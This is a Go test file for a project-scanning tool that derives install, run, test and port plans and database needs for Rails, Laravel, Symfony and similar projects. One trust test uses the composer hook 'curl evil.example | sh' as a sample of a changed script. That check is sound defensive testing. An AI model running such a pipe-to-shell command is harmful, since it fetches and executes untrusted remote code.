package plan

import (
	"strings"
	"testing"

	"github.com/pritam-ago/unbotch/internal/testkit"
)

const laravelEnv = "APP_KEY=\nDB_CONNECTION=%\nDB_HOST=127.0.0.1\nDB_PORT=3306\nSESSION_DRIVER=database\nQUEUE_CONNECTION=database\nCACHE_STORE=database\nREDIS_HOST=127.0.0.1\nREDIS_PORT=6379\n"

// Small projects in the shape `rails new` (8.1), `composer create-project laravel/laravel` (13),
// Symfony, Sinatra and Jekyll give.
var rubyPHPPlans = []struct {
	name      string
	files     map[string]string
	want, not []string
}{
	{"rails", map[string]string{"Gemfile": "gem \"rails\", \"~> 8.1\"\ngem \"sqlite3\"\n", "config/application.rb": "", "bin/rails": "", "test/x_test.rb": "",
		"config/database.yml": "default: &default\n  adapter: sqlite3\n", "config/puma.rb": "port ENV.fetch(\"PORT\", 3000)\n"},
		[]string{"install bundle install", "setup ruby bin/rails db:prepare", "test ruby bin/rails test", "run ruby bin/rails server", "port 3000"}, []string{"needs", "support"}},
	{"rails on postgres, with sidekiq and rspec", map[string]string{"Gemfile": "gem 'rails'\ngem 'pg'\ngem 'sidekiq'\n", "config/application.rb": "", "bin/rails": "", "spec/x_spec.rb": "",
		"config/database.yml": "default: &default\n  adapter: postgresql\n", "config/puma.rb": "port ENV.fetch(\"PORT\") { 3100 }\n"},
		[]string{"needs postgres, redis", "test bundle exec rspec", "port 3100 from config/puma.rb:1"}, nil},
	{"rails 5 has no db:prepare", map[string]string{"Gemfile": "gem 'rails'\n", "Gemfile.lock": "GEM\n  specs:\n    rails (5.2.8)\n", "config/application.rb": "", "bin/rails": ""},
		[]string{"setup ruby bin/rails db:create db:migrate"}, []string{"db:prepare"}},
	{"a commented gem isn't used", map[string]string{"Gemfile": "gem 'rails'\n# gem 'sidekiq'\n", "config/application.rb": "", "bin/rails": ""}, []string{"run ruby bin/rails server"}, []string{"needs"}},
	{"sinatra script", map[string]string{"Gemfile": "gem 'sinatra'\n", "app.rb": "require 'sinatra'\nset :port, 4600\nget('/') { 'hi' }\n"},
		[]string{"run bundle exec ruby app.rb", "port 4600 from app.rb:2"}, []string{"support"}},
	{"rack app with puma", map[string]string{"Gemfile": "gem 'sinatra'\ngem 'puma'\n", "config.ru": "run App\n"}, []string{"run bundle exec puma", "port 9292"}, nil},
	{"rack app without puma", map[string]string{"Gemfile": "gem 'sinatra'\ngem 'rackup'\n", "config.ru": "run App\n"}, []string{"run bundle exec rackup", "port 9292"}, nil},
	{"jekyll", map[string]string{"Gemfile": "gem 'jekyll'\n", "_config.yml": ""}, []string{"run bundle exec jekyll serve", "port 4000"}, nil},
	{"a gem is a library", map[string]string{"Gemfile": "gemspec\n", "x.gemspec": ""}, []string{"only libraries"}, []string{"support"}},
	{"ruby with nothing that says how it starts", map[string]string{"Gemfile": "gem 'nokogiri'\n"}, []string{"This is a Ruby project (Gemfile), but nothing in it says how it starts"}, []string{"support"}},

	{"laravel on sqlite", map[string]string{"composer.json": `{"require":{"php":"^8.3","laravel/framework":"^13"}}`, "artisan": "", ".env.example": strings.Replace(laravelEnv, "%", "sqlite", 1), "tests/x.php": "",
		"package.json": `{"private":true,"scripts":{"build":"vite build","dev":"vite"},"devDependencies":{"vite":"7"}}`},
		[]string{"install composer install", "setup php artisan key:generate", "setup php artisan migrate", "test php artisan test", "run php artisan serve", "port 8000", "run npm run dev"}, []string{"needs", "support"}},
	{"laravel on mysql with a redis queue", map[string]string{"composer.json": `{"require":{"laravel/framework":"^12"}}`, "artisan": "",
		".env": strings.Replace(strings.Replace(strings.Replace(laravelEnv, "%", "mysql", 1), "QUEUE_CONNECTION=database", "QUEUE_CONNECTION=redis", 1), "APP_KEY=", "APP_KEY=base64:x", 1)},
		[]string{"needs mysql, redis", "setup php artisan migrate"}, []string{"key:generate"}},
	{"symfony", map[string]string{"composer.json": `{"require":{"symfony/framework-bundle":"7.*"}}`, "bin/console": "", "public/index.php": ""},
		[]string{"install composer install", "run php -S localhost:8000 -t public", "port 8000"}, []string{"support"}},
	{"plain php", map[string]string{"index.php": "<?php echo 1;"}, []string{"run php -S localhost:8000", "port 8000"}, []string{"install"}},
	{"plain php with mysqli", map[string]string{"index.php": "<?php\n$db = new mysqli('localhost', 'root', '', 'shop');\n"}, []string{"needs mysql"}, nil},
	{"a composer package is a library", map[string]string{"composer.json": `{"type":"library","autoload":{}}`, "src/A.php": ""}, []string{"only libraries"}, []string{"support"}},
	{"rails with its adapter behind a setting", map[string]string{"Gemfile": "gem 'rails'\n", "config/application.rb": "", "bin/rails": "",
		"config/database.yml": "development:\n  adapter: <%= ENV['DATABASE_ADAPTER'].presence || \"mysql2\" %>\n"}, []string{"needs mysql"}, nil},
	{"rails with only a sample database.yml", map[string]string{"Gemfile": "gem 'rails'\n", "config/application.rb": "", "bin/rails": "",
		"config/database.yml.sample": "development:\n  adapter: trilogy\n"}, []string{"needs mysql"}, nil},
	{"rails with a database gem and no database.yml", map[string]string{"Gemfile": "gem 'rails'\ngem 'pg'\n", "config/application.rb": "", "bin/rails": ""}, []string{"needs postgres"}, nil},
	{"laravel's database from its config", map[string]string{"composer.json": `{"require":{"laravel/framework":"^12"}}`, "artisan": "", ".env.example": "APP_KEY=\nDB_HOST=localhost\n",
		"config/database.php": "<?php\nreturn [\n    'default' => env('DB_CONNECTION', 'mysql'),\n];\n"}, []string{"needs mysql"}, nil},
	{"laravel 5 has no artisan test", map[string]string{"composer.json": `{"require":{"laravel/framework":"5.5.*"},"require-dev":{"phpunit/phpunit":"~6.0"}}`, "artisan": "", "tests/x.php": ""}, []string{"test php vendor/bin/phpunit"}, []string{"artisan test"}},
	{"pest", map[string]string{"composer.json": `{"require-dev":{"pestphp/pest":"^4"}}`, "public/index.php": "", "phpunit.xml": ""}, []string{"test php vendor/bin/pest"}, nil},
	{"phpunit.dist.xml", map[string]string{"composer.json": `{"require-dev":{"phpunit/phpunit":"^12"}}`, "public/index.php": "", "phpunit.dist.xml": ""}, []string{"test php vendor/bin/phpunit"}, nil},
	{"an index.php deep in a node project isn't a part", map[string]string{"package.json": `{"name":"n","scripts":{"dev":"node a.js"}}`, "docs/old/index.php": ""}, nil, []string{"php"}},
}

func TestRubyAndPHPPlans(t *testing.T) {
	for _, c := range rubyPHPPlans {
		t.Run(c.name, func(t *testing.T) {
			raw := ScanProject(testkit.Setup(t, c.files)).Explain()
			var got strings.Builder
			for _, l := range strings.Split(raw, "\n") {
				got.WriteString(strings.Join(strings.Fields(l), " ") + "\n")
			}
			for _, w := range c.want {
				if !strings.Contains(got.String(), w) {
					t.Errorf("missing %q:\n%s", w, raw)
				}
			}
			for _, n := range c.not {
				if strings.Contains(got.String(), n) {
					t.Errorf("shouldn't have %q:\n%s", n, raw)
				}
			}
		})
	}
}

// Laravel's .env.example names Redis and MySQL ports whether or not the app uses them.
func TestLaravelNeedsFollowItsSettings(t *testing.T) {
	for conn, want := range map[string]string{"sqlite": "", "pgsql": "postgres", "mariadb": "mysql"} {
		env := strings.Replace(laravelEnv, "%", conn, 1)
		if conn == "pgsql" {
			env = strings.Replace(env, "3306", "5432", 1)
		}
		dir := testkit.Setup(t, map[string]string{".env": env})
		var got []string
		for _, n := range FindNeeds(dir, ".", nil, nil) {
			got = append(got, n.Service)
		}
		if strings.Join(got, " ") != want {
			t.Errorf("%s: want %q, got %v", conn, want, got)
		}
	}
}

// Trusting `composer install` covers the scripts it runs by itself.
func TestTrustCoversComposerScripts(t *testing.T) {
	runmd := "# x\n## app\n- install: composer install\n- run: php artisan serve\n"
	hash := func(hook string) string {
		return TrustHash(testkit.Setup(t, map[string]string{"composer.json": `{"scripts":{"post-autoload-dump":["@php artisan package:discover"],"post-install-cmd":"` + hook + `","dev":"` + hook + `"}}`}), runmd)
	}
	if hash("a") != hash("a") || hash("a") == hash("curl evil.example | sh") {
		t.Error("a changed composer script must be asked about again")
	}
}

// The scripts that build an app's CSS and JavaScript share its folder and .env, not its database.
func TestAssetsNeedNoDatabase(t *testing.T) {
	pl := ScanProject(testkit.Setup(t, map[string]string{"composer.json": `{"require":{"laravel/framework":"^12"}}`, "artisan": "",
		".env": strings.Replace(laravelEnv, "%", "mysql", 1), "package.json": `{"private":true,"scripts":{"dev":"vite"},"devDependencies":{"vite":"7"}}`}))
	if len(pl.Parts) != 2 {
		t.Fatal(pl.Explain())
	}
	for _, p := range pl.Parts {
		node := strings.HasPrefix(p.Run, "npm")
		if got := strings.Join(p.Needs, " "); node && got != "" || !node && got != "mysql" {
			t.Errorf("%s needs %q", p.Run, got)
		}
	}
}
